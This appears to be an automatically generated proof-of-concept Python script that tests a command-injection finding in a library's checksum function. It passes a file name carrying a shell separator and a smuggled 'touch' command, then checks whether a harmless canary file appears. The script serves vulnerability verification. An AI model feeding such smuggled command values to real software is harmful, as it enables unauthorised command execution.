"""VulnFlow PoC for finding e3acd8a4ba415e8d (CWE-78 at tinyarchive/__init__.py:23).

Canary: a file *name* that contains a shell separator followed by `touch <canary>`.
Reproduced if the canary file appears, i.e. part of a data argument was executed as a
command. The injected command only creates an empty marker file in the sandbox /tmp.
Assumed signature: checksum(path) -- edit the call if it differs.
"""
import os
import secrets
import sys

from tinyarchive import checksum as target

token = secrets.token_hex(8)
canary = f"/tmp/vulnflow_canary_{token}"
data = "/tmp/data.txt"
with open(data, "w") as fh:
    fh.write("payload-free test data\n")

try:
    target(f"{data}; touch {canary}")
except Exception as exc:
    print(f"VULNFLOW_RESULT not_reproduced call raised {type(exc).__name__}: {exc}")
    sys.exit(1)

if os.path.exists(canary):
    print(f"VULNFLOW_RESULT reproduced injected command created {canary}")
    sys.exit(0)
print("VULNFLOW_RESULT not_reproduced argument was not interpreted by a shell")
sys.exit(1)
